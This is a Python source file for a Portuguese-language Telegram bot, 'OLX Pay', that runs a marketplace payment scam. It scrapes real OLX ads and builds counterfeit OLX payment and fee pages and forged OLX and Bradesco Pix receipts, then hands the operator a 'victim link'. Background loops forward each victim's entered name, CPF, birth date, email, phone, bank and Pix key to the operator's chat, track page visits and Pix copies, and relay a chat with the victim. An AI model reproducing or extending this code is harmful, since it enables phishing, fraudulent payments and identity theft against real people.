"""Bot OLX Pay - 6 etapas, gera paginas, comprovante e recibo, avisa os eventos."""
import asyncio
import glob
import json
import os
import random
import string
from datetime import datetime
import requests

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ConversationHandler, ContextTypes, filters,
)

from scraper import Anuncio, scrape, scrape_manual

BASE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(BASE, "out")
os.makedirs(OUT, exist_ok=True)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
SITE_URL = os.environ.get("SITE_URL", "https://olxpay-bot.onrender.com").rstrip("/")
CHAT_OPERADOR = int(os.environ.get("CHAT_OPERADOR", "0") or 0)
ADMIN_IDS = {int(x) for x in os.environ.get("ADMIN_IDS", "").split(",") if x.strip().isdigit()}

(ST_LINK, ST_MANUAL, ST_COMPRADORA, ST_PIX, ST_TAXA,
 ST_DESCONTO, ST_FORMA, ST_QR, ST_QR_VALOR, ST_QR_CODIGO, ST_RESPONDER) = range(11)


def _codigo_venda() -> str:
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=15))


def _moeda(valor: float) -> str:
    return f"R$ {valor:,.2f}".replace(",", "X").replace(".", ",").replace("X", ".")


def _render_template(nome: str, **ctx) -> str:
    """Renderiza <nome>.html da raiz do projeto (ou de templates/, se houver)."""
    try:
        from pages import CSS
    except Exception:
        CSS = ""
    from jinja2 import Environment, FileSystemLoader, ChoiceLoader
    env = Environment(loader=ChoiceLoader([
        FileSystemLoader(BASE),
        FileSystemLoader(os.path.join(BASE, "templates")),
    ]))
    return env.get_template(nome).render(css=CSS, **ctx)


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "👋 <b>OLX Pay — Bot do Operador</b>\n\n"
        "Manda <b>/novo</b> para começar uma venda.\n"
        "Fluxo: link do anúncio → compradora → Pix → taxa → desconto → forma de pagamento.",
        parse_mode="HTML",
    )
    return ConversationHandler.END


async def novo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data.clear()
    await update.message.reply_text(
        "🔗 <b>Etapa 1/6 — Link do anúncio</b>\n\n"
        "Cole o link do anúncio da OLX aqui:",
        parse_mode="HTML",
    )
    return ST_LINK


async def recebeu_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    url = update.message.text.strip()
    if "olx" not in url.lower():
        await update.message.reply_text("⚠️ Isso não parece um link da OLX. Cola o link do anúncio:")
        return ST_LINK
    msg = await update.message.reply_text("⏳ Lendo o anúncio... (pode demorar até 1 minuto)")
    try:
        anuncio = scrape(url)
        if not anuncio.titulo:
            raise RuntimeError("titulo vazio")
        context.user_data["anuncio"] = anuncio
        await msg.edit_text(
            f"✅ <b>Link validado com sucesso!</b>\n\n"
            f"📦 {anuncio.titulo}\n"
            f"💰 {_moeda(anuncio.preco)}\n"
            f"📸 Fotos: {len(anuncio.fotos)}\n\n"
            f"👤 <b>Etapa 2/6 — Nome da compradora</b>\n\n"
            f"Digite o nome da pessoa que está comprando:",
            parse_mode="HTML",
        )
        return ST_COMPRADORA
    except Exception as e:
        print(f"[bot] scrape falhou: {e}")
        await msg.edit_text(
            "⚠️ Não consegui ler o anúncio automaticamente.\n\n"
            "Me diga título e preço na mão:\n"
            "Formato: <b>TITULO | PRECO</b>\n\nEx: <code>TV Samsung LED 32 | 550</code>",
            parse_mode="HTML",
        )
        return ST_MANUAL


async def recebeu_manual(update: Update, context: ContextTypes.DEFAULT_TYPE):
    texto = update.message.text.strip()
    try:
        titulo, preco_txt = [p.strip() for p in texto.split("|", 1)]
        preco = float(preco_txt.replace("R$", "").replace(",", ".").strip())
    except Exception:
        await update.message.reply_text("⚠️ Formato inválido. Use: <b>TITULO | PRECO</b>", parse_mode="HTML")
        return ST_MANUAL
    a = scrape_manual("")
    a.titulo, a.preco = titulo, preco
    context.user_data["anuncio"] = a
    await update.message.reply_text(
        f"✅ Anúncio registrado manualmente:\n📦 {titulo}\n💰 {_moeda(preco)}\n\n"
        "👤 <b>Etapa 2/6 — Nome da compradora</b>\n\nDigite o nome da pessoa que está comprando:",
        parse_mode="HTML",
    )
    return ST_COMPRADORA


async def recebeu_compradora(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["compradora"] = update.message.text.strip()
    await update.message.reply_text(
        "💠 <b>Etapa 3/6 — Pix / QR Code</b>\n\n"
        "Envie a <b>foto do QR Code</b> ou cole o <b>código Pix copia e cola</b> "
        "que a vítima vai pagar:",
        parse_mode="HTML",
    )
    return ST_PIX


async def recebeu_pix(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.message.photo:
        photo = update.message.photo[-1]
        file = await photo.get_file()
    elif update.message.document:
        file = await update.message.document.get_file()
        path = os.path.join(OUT, f"qr_temp_{update.effective_user.id}.png")
        await file.download_to_drive(path)
        context.user_data["pix_path"] = path
        context.user_data.pop("pix_code", None)
    elif update.message.text:
        context.user_data["pix_code"] = update.message.text.strip()
        context.user_data.pop("pix_path", None)
    else:
        await update.message.reply_text("Envie a foto do QR Code ou o código Pix copia e cola:")
        return ST_PIX
    await update.message.reply_text(
        "💰 <b>Etapa 4/6 — Taxa de ativação</b>\n\n"
        "Quanto vai cobrar de taxa? Digite só o valor (ex: <code>150</code> ou <code>49.90</code>):",
        parse_mode="HTML",
    )
    return ST_TAXA


async def recebeu_taxa(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        taxa = float(update.message.text.strip().replace("R$", "").replace(",", "."))
    except Exception:
        await update.message.reply_text("⚠️ Digite só o valor numérico, ex: <code>150</code>", parse_mode="HTML")
        return ST_TAXA
    context.user_data["taxa"] = taxa
    await update.message.reply_text(
        "🏷️ <b>Etapa 5/6 — Desconto</b>\n\n"
        "Quantos % de desconto a vítima vai ver? Digite só o número (ex: <code>0</code> ou <code>10</code>):",
        parse_mode="HTML",
    )
    return ST_DESCONTO


async def recebeu_desconto(update: Update, context: ContextTypes.DEFAULT_TYPE):
    texto = (update.message.text or "").strip().lower()
    if texto in ("nenhum", "nenhuma", "nao", "não", "sem desconto", "zero", "0%", "vazio"):
        context.user_data["desconto"] = 0.0
    else:
        try:
            # Aceita "10", "10%", "10 %", "R$ 10" e "10,5"
            import re
            numeros = re.findall(r"\d+(?:[.,]\d+)?", texto)
            context.user_data["desconto"] = float(numeros[0].replace(",", ".")) if numeros else 0.0
        except Exception:
            await update.message.reply_text(
                "⚠️ Digite só o número do desconto, ex: <code>10</code> — "
                "ou digite <b>nenhum</b> para deixar sem desconto.",
                parse_mode="HTML",
            )
            return ST_DESCONTO
    kb = InlineKeyboardMarkup([[
        InlineKeyboardButton("💠 PIX", callback_data="forma_pix"),
        InlineKeyboardButton("💳 CARTÃO", callback_data="forma_cartao"),
    ]])
    await update.message.reply_text(
        "💳 <b>Etapa 6/6 — Forma de pagamento</b>\n\nEscolha a forma de pagamento:",
        parse_mode="HTML", reply_markup=kb,
    )
    return ST_FORMA


async def recebeu_forma(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    context.user_data["forma"] = "PIX" if query.data == "forma_pix" else "CARTÃO"
    await query.edit_message_text(f"⏳ Gerando as páginas ({context.user_data['forma']})...")
    try:
        await gerar_tudo(update, context)
    except Exception as e:
        print(f"[bot] gerar_tudo falhou: {e}")
        try:
            await query.message.reply_text(
                f"⚠️ Deu erro gerando as páginas ({e}).\nManda /novo e tenta de novo.",
                parse_mode="HTML")
        except Exception:
            pass
    return ConversationHandler.END


def _garantir_qr(codigo: str, pasta: str, ud: dict):
    destino = os.path.join(pasta, "qr.png")
    if ud.get("pix_path") and os.path.exists(ud["pix_path"]):
        import shutil
        shutil.copyfile(ud["pix_path"], destino)
    elif ud.get("pix_code"):
        import qrcode
        qrcode.make(ud["pix_code"]).save(destino)
    else:
        import qrcode
        qrcode.make(f"OLXPAY-{codigo}").save(destino)
    return destino


def _baixar_fotos(anuncio, pasta: str) -> list:
    """Baixa as fotos do anuncio para a pasta da venda; devolve nomes locais."""
    locais = []
    for i, url in enumerate((anuncio.fotos or [])[:4]):
        try:
            r = requests.get(url, timeout=10, headers={"User-Agent": "Mozilla/5.0"})
            r.raise_for_status()
            nome = f"foto_{i}.jpg"
            with open(os.path.join(pasta, nome), "wb") as f:
                f.write(r.content)
            locais.append(nome)
        except Exception as e:
            print(f"[bot] foto {i} nao baixou ({e}), usando url remota")
            locais.append(url)
    return locais


async def gerar_tudo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    ud = context.user_data
    anuncio: Anuncio = ud["anuncio"]
    compradora = ud.get("compradora", "")
    taxa = float(ud.get("taxa", 0))
    codigo = _codigo_venda()
    pasta = os.path.join(OUT, codigo)
    os.makedirs(pasta, exist_ok=True)
    data_venda = datetime.now().strftime("%d de %B de %Y as %H:%M")

    _garantir_qr(codigo, pasta, ud)
    pix_code = ud.get("pix_code", f"OLXPAY-{codigo}")

    # Comprovante OLX (PNG) + Recibo Pix (PDF) - tolera falha e segue
    try:
        from comprovantes import gerar_comprovante_olx
        gerar_comprovante_olx(anuncio, compradora, codigo,
                              os.path.join(pasta, "comprovante_olx.png"))
    except Exception as e:
        print(f"[bot] comprovante_olx falhou: {e}")
    try:
        from recibo_bradesco import gerar_recibo_pix_pdf
        gerar_recibo_pix_pdf(anuncio.preco, compradora,
                             os.path.join(pasta, "recibo.pdf"))
    except Exception as e:
        print(f"[bot] recibo falhou: {e}")

    chat_origem = None
    try:
        chat_origem = update.effective_chat.id
    except Exception:
        chat_origem = None
    with open(os.path.join(pasta, "venda_info.json"), "w", encoding="utf-8") as f:
        json.dump({"chat_id": chat_origem, "compradora": compradora,
                   "titulo": anuncio.titulo, "preco": anuncio.preco, "taxa": taxa,
                   "pix_code": pix_code, "fotos": anuncio.fotos},
                  f, ensure_ascii=False, indent=2)

    anuncio.fotos = _baixar_fotos(anuncio, pasta)

    ctx = dict(anuncio=anuncio, compradora=compradora, codigo_venda=codigo,
               data_venda=data_venda, taxa=taxa, pix_code=pix_code)
    for nome in ("venda", "taxa", "dados", "pagamento"):
        with open(os.path.join(pasta, f"{nome}.html"), "w", encoding="utf-8") as f:
            f.write(_render_template(f"{nome}.html", **ctx))

    link = f"{SITE_URL}/site/{codigo}"
    texto = (
        f"✅ <b>Venda gerada!</b>\n\n"
        f"📦 {anuncio.titulo}\n💰 {_moeda(anuncio.preco)}\n"
        f"👤 Compradora: {compradora}\n💰 Taxa: {_moeda(taxa)}\n"
        f"💳 Forma: {ud.get('forma', '')}\n\n"
        f"🔗 <b>Link da vítima:</b>\n{link}"
    )
    if update.callback_query:
        await update.callback_query.message.reply_text(texto, parse_mode="HTML")
        try:
            with open(os.path.join(pasta, "comprovante_olx.png"), "rb") as f:
                await update.callback_query.message.reply_photo(f, caption="🧾 Comprovante OLX")
        except Exception:
            pass
        try:
            with open(os.path.join(pasta, "recibo.pdf"), "rb") as f:
                await update.callback_query.message.reply_document(f, caption="🧾 Recibo Pix")
        except Exception:
            pass
    elif update.message:
        await update.message.reply_text(texto, parse_mode="HTML")


async def cancelar(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("❌ Cancelado. Manda /novo para começar de novo.")
    return ConversationHandler.END


async def checar_preenchimentos(app):
    """Compatibilidade: fichas antigas em out/dados_<codigo>.json."""
    vistos = set()
    while True:
        await asyncio.sleep(3)
        for caminho in glob.glob(os.path.join(OUT, "dados_*.json")):
            if caminho in vistos:
                continue
            vistos.add(caminho)
            try:
                with open(caminho, encoding="utf-8") as f:
                    d = json.load(f)
            except Exception:
                continue
            try:
                await app.bot.send_message(
                    chat_id=CHAT_OPERADOR,
                    text=(f"🔔 <b>DADOS PREENCHIDOS (formato antigo)</b>\n"
                          f"👤 {d.get('nome', '')}\n📧 {d.get('email', '')}\n"
                          f"📱 {d.get('telefone', '')}"),
                    parse_mode="HTML")
            except Exception as e:
                print(f"[fichas] erro: {e}")


async def checar_eventos(app):
    """Vigia out/eventos_<codigo>.json e avisa: dados, pagamento e copia do Pix."""
    vistos = {}  # codigo -> quantidade de eventos ja enviados
    while True:
        await asyncio.sleep(3)
        for caminho in glob.glob(os.path.join(OUT, "eventos_*.json")):
            codigo = os.path.basename(caminho)[8:-5]
            try:
                with open(caminho, encoding="utf-8") as f:
                    eventos = json.load(f)
            except Exception:
                continue
            inicio = vistos.get(codigo, 0)
            for ev in eventos[inicio:]:
                tipo, quando = ev.get("tipo"), ev.get("quando", "")
                if tipo == "dados_preenchidos":
                    d = ev.get("dados", {})
                    texto = (
                        f"🔔 <b>NOVA VÍTIMA — DADOS PREENCHIDOS</b>\n"
                        f"🛒 Produto: {d.get('produto', '')}\n"
                        f"💰 Taxa: R$ {d.get('taxa', '')}\n"
                        f"📦 Código: <b>{codigo}</b>\n\n"
                        f"👤 Nome: {d.get('nome', '')}\n"
                        f"🪪 CPF: {d.get('cpf', '')}\n"
                        f"🎂 Nascimento: {d.get('nascimento', '')}\n"
                        f"📧 E-mail: {d.get('email', '')}\n"
                        f"📱 Telefone: {d.get('telefone', '')}\n"
                        f"🏦 Banco: {d.get('banco', '')}\n"
                        f"🔑 Chave Pix: {d.get('chavepix', '')}\n"
                        f"🕒 {quando}"
                    )
                elif tipo == "pagamento_acessado":
                    texto = f"💳 <b>ENTROU NA PÁGINA DE PAGAMENTO</b>\n📦 Código: <b>{codigo}</b>\n🕒 {quando}"
                elif tipo == "pix_copiado":
                    texto = f"📋 <b>COPIOU O PIX</b>\n📦 Código: <b>{codigo}</b>\n🕒 {quando}"
                else:
                    continue
                # Vai pro grupo/chat onde essa venda foi feita (fallback: CHAT_OPERADOR)
                destino = CHAT_OPERADOR
                try:
                    info_path = os.path.join(OUT, codigo, "venda_info.json")
                    if os.path.exists(info_path):
                        with open(info_path, encoding="utf-8") as f:
                            destino = json.load(f).get("chat_id") or CHAT_OPERADOR
                except Exception:
                    pass
                try:
                    await app.bot.send_message(chat_id=destino, text=texto, parse_mode="HTML")
                except Exception as e:
                    print(f"[eventos] erro ao avisar: {e}")
            vistos[codigo] = len(eventos)


async def _info_venda(codigo: str) -> dict:
    with open(os.path.join(OUT, codigo, "venda_info.json"), encoding="utf-8") as f:
        return json.load(f)


def _anuncio_info(info: dict) -> Anuncio:
    a = Anuncio()
    a.titulo = info.get("titulo", "")
    a.preco = float(info.get("preco", 0) or 0)
    a.fotos = info.get("fotos", []) or []
    return a


def _salvar_info(codigo: str, info: dict):
    with open(os.path.join(OUT, codigo, "venda_info.json"), "w", encoding="utf-8") as f:
        json.dump(info, f, ensure_ascii=False, indent=2)


def _rerender_pagamento(codigo: str, info: dict):
    ctx = dict(anuncio=_anuncio_info(info), compradora=info.get("compradora", ""),
               codigo_venda=codigo, data_venda="",
               taxa=float(info.get("taxa", 0) or 0),
               pix_code=info.get("pix_code", f"OLXPAY-{codigo}"))
    with open(os.path.join(OUT, codigo, "pagamento.html"), "w", encoding="utf-8") as f:
        f.write(_render_template("pagamento.html", **ctx))


def _rerender_taxa(codigo: str, info: dict):
    ctx = dict(anuncio=_anuncio_info(info), compradora=info.get("compradora", ""),
               codigo_venda=codigo, data_venda="",
               taxa=float(info.get("taxa", 0) or 0),
               pix_code=info.get("pix_code", f"OLXPAY-{codigo}"))
    with open(os.path.join(OUT, codigo, "taxa.html"), "w", encoding="utf-8") as f:
        f.write(_render_template("taxa.html", **ctx))


async def qr_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "Use assim:\n\n<code>/qr CODIGO</code>\n\nExemplo: <code>/qr ABC123XYZ</code>",
            parse_mode="HTML",
        )
        return ConversationHandler.END
    codigo = context.args[0].strip().upper()
    if not os.path.isdir(os.path.join(OUT, codigo)):
        await update.message.reply_text(
            f"⚠️ Venda <b>{codigo}</b> não encontrada. Gere a venda com /novo primeiro.",
            parse_mode="HTML",
        )
        return ConversationHandler.END
    context.user_data["atualizar_codigo"] = codigo
    kb = InlineKeyboardMarkup([[
        InlineKeyboardButton("💰 Mudar valor do QR", callback_data="qr_valor"),
        InlineKeyboardButton("📷 Atualizar o código atual", callback_data="qr_codigo"),
    ]])
    await update.message.reply_text(
        f"🔄 <b>Atualizar QR — venda {codigo}</b>\n\nO que você quer fazer?",
        parse_mode="HTML", reply_markup=kb,
    )
    return ST_QR


async def qr_opcao(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.data == "qr_valor":
        await query.edit_message_text(
            "💰 <b>Mudar valor do QR</b>\n\n"
            "Digite o <b>novo valor</b> do QR (ex: <code>180</code> ou <code>49.90</code>):",
            parse_mode="HTML",
        )
        return ST_QR_VALOR
    await query.edit_message_text(
        "📷 <b>Atualizar o código atual</b>\n\n"
        "Envie a <b>nova foto do QR</b>, o <b>arquivo</b> ou o <b>código Pix</b>:",
        parse_mode="HTML",
    )
    return ST_QR_CODIGO


async def qr_valor_recebe(update: Update, context: ContextTypes.DEFAULT_TYPE):
    codigo = context.user_data.get("atualizar_codigo")
    try:
        novo_valor = float(update.message.text.strip().replace("R$", "").replace(",", "."))
    except Exception:
        await update.message.reply_text("⚠️ Digite só o valor numérico, ex: <code>180</code>", parse_mode="HTML")
        return ST_QR_VALOR
    try:
        info = await _info_venda(codigo)
    except Exception:
        await update.message.reply_text("⚠️ Venda não encontrada. Use: <code>/qr CODIGO</code>", parse_mode="HTML")
        return ConversationHandler.END
    info["taxa"] = novo_valor
    _salvar_info(codigo, info)
    _rerender_taxa(codigo, info)
    _rerender_pagamento(codigo, info)
    await update.message.reply_text(
        f"✅ Valor do QR atualizado para <b>{_moeda(novo_valor)}</b> na venda <b>{codigo}</b>!",
        parse_mode="HTML",
    )
    return ConversationHandler.END


async def qr_codigo_recebe(update: Update, context: ContextTypes.DEFAULT_TYPE):
    codigo = context.user_data.get("atualizar_codigo")
    if not codigo or not os.path.isdir(os.path.join(OUT, codigo)):
        await update.message.reply_text("⚠️ Use: <code>/qr CODIGO</code>", parse_mode="HTML")
        return ConversationHandler.END
    pasta = os.path.join(OUT, codigo)
    destino = os.path.join(pasta, "qr.png")
    if update.message.photo:
        await (await update.message.photo[-1].get_file()).download_to_drive(destino)
    elif update.message.document:
        await (await update.message.document.get_file()).download_to_drive(destino)
    elif update.message.text:
        pix_code = update.message.text.strip()
        import qrcode
        qrcode.make(pix_code).save(destino)
        try:
            info = await _info_venda(codigo)
            info["pix_code"] = pix_code
            _salvar_info(codigo, info)
        except Exception:
            pass
    else:
        await update.message.reply_text("Envie a foto, o arquivo ou o código Pix:")
        return ST_QR_CODIGO
    try:
        _rerender_pagamento(codigo, await _info_venda(codigo))
    except Exception as e:
        print(f"[qr] re-render falhou: {e}")
    await update.message.reply_text(f"✅ QR atualizado na venda <b>{codigo}</b>!", parse_mode="HTML")
    return ConversationHandler.END


async def responder_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "Use assim:\n\n<code>/responder CODIGO</code>\n\n"
            "Depois digite a mensagem para a vítima.",
            parse_mode="HTML",
        )
        return ConversationHandler.END
    codigo = context.args[0].strip().upper()
    if not os.path.isdir(os.path.join(OUT, codigo)):
        await update.message.reply_text(f"⚠️ Venda <b>{codigo}</b> não encontrada.", parse_mode="HTML")
        return ConversationHandler.END
    context.user_data["responder_codigo"] = codigo
    await update.message.reply_text(f"✍️ Digite a mensagem para a vítima da venda <b>{codigo}</b>:", parse_mode="HTML")
    return ST_RESPONDER


async def responder_recebe(update: Update, context: ContextTypes.DEFAULT_TYPE):
    codigo = context.user_data.get("responder_codigo")
    pasta = os.path.join(OUT, codigo)
    caminho = os.path.join(pasta, "mensagens.json")
    msgs = []
    if os.path.exists(caminho):
        try:
            with open(caminho, encoding="utf-8") as f:
                msgs = json.load(f)
        except Exception:
            msgs = []
    msgs.append({"remetente": "operador", "texto": update.message.text.strip(),
                 "quando": datetime.now().strftime("%H:%M")})
    with open(caminho, "w", encoding="utf-8") as f:
        json.dump(msgs, f, ensure_ascii=False, indent=2)
    await update.message.reply_text(f"✅ Mensagem enviada para a vítima da venda <b>{codigo}</b>!", parse_mode="HTML")
    return ConversationHandler.END


def _grupos_ativos() -> set:
    caminho = os.path.join(OUT, "grupos_ativos.json")
    if os.path.exists(caminho):
        try:
            with open(caminho, encoding="utf-8") as f:
                return set(json.load(f))
        except Exception:
            return set()
    return set()


async def ativar(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        await update.message.reply_text("🔒 Só o admin pode ativar o bot neste grupo.")
        return
    grupos = _grupos_ativos()
    grupos.add(update.effective_chat.id)
    with open(os.path.join(OUT, "grupos_ativos.json"), "w", encoding="utf-8") as f:
        json.dump(sorted(grupos), f)
    await update.message.reply_text("✅ Bot ativado neste grupo! Use /novo para começar uma venda.")


async def checar_chat(app):
    """Vigia mensagens da vitima e avisa no chat de origem da venda."""
    vistos = {}
    while True:
        await asyncio.sleep(3)
        for caminho in glob.glob(os.path.join(OUT, "*", "mensagens.json")):
            pasta = os.path.dirname(caminho)
            codigo = os.path.basename(pasta)
            try:
                with open(caminho, encoding="utf-8") as f:
                    msgs = json.load(f)
            except Exception:
                continue
            inicio = vistos.get(codigo, 0)
            for msg in msgs[inicio:]:
                if msg.get("remetente") == "vitima":
                    destino = CHAT_OPERADOR
                    try:
                        destino = (await _info_venda(codigo)).get("chat_id") or CHAT_OPERADOR
                    except Exception:
                        pass
                    try:
                        await app.bot.send_message(
                            chat_id=destino,
                            text=f"💬 <b>CHAT — VITIMA ({codigo})</b>\n\n{msg.get('texto', '')}\n\nResponda com: <code>/responder {codigo}</code>",
                            parse_mode="HTML",
                        )
                    except Exception as e:
                        print(f"[chat] erro: {e}")
            vistos[codigo] = len(msgs)


async def main_async():
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN nao configurada")
    app = Application.builder().token(BOT_TOKEN).build()
    conv = ConversationHandler(
        entry_points=[CommandHandler("novo", novo), CommandHandler("qr", qr_start),
                        CommandHandler("responder", responder_start)],
        states={
            ST_LINK: [MessageHandler(filters.TEXT & ~filters.COMMAND, recebeu_link)],
            ST_MANUAL: [MessageHandler(filters.TEXT & ~filters.COMMAND, recebeu_manual)],
            ST_COMPRADORA: [MessageHandler(filters.TEXT & ~filters.COMMAND, recebeu_compradora)],
            ST_PIX: [MessageHandler(filters.PHOTO, recebeu_pix),
                     MessageHandler(filters.TEXT & ~filters.COMMAND, recebeu_pix)],
            ST_TAXA: [MessageHandler(filters.TEXT & ~filters.COMMAND, recebeu_taxa)],
            ST_DESCONTO: [MessageHandler(filters.TEXT & ~filters.COMMAND, recebeu_desconto)],
            ST_FORMA: [CallbackQueryHandler(recebeu_forma, pattern="^forma_")],
            ST_QR: [CallbackQueryHandler(qr_opcao, pattern="^qr_(valor|codigo)$")],
            ST_QR_VALOR: [MessageHandler(filters.TEXT & ~filters.COMMAND, qr_valor_recebe)],
            ST_QR_CODIGO: [MessageHandler(filters.PHOTO, qr_codigo_recebe),
                           MessageHandler(filters.Document.ALL, qr_codigo_recebe),
                           MessageHandler(filters.TEXT & ~filters.COMMAND, qr_codigo_recebe)],
            ST_RESPONDER: [MessageHandler(filters.TEXT & ~filters.COMMAND, responder_recebe)],
        },
        fallbacks=[CommandHandler("cancelar", cancelar)],
        allow_reentry=True,
    )
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("ativar", ativar))
    app.add_handler(conv)
    await app.initialize()
    await app.start()
    await app.updater.start_polling()
    asyncio.create_task(checar_preenchimentos(app))
    asyncio.create_task(checar_eventos(app))
    asyncio.create_task(checar_chat(app))
    print("🤖 Bot rodando...")
    await asyncio.Event().wait()


if __name__ == "__main__":
    asyncio.run(main_async())
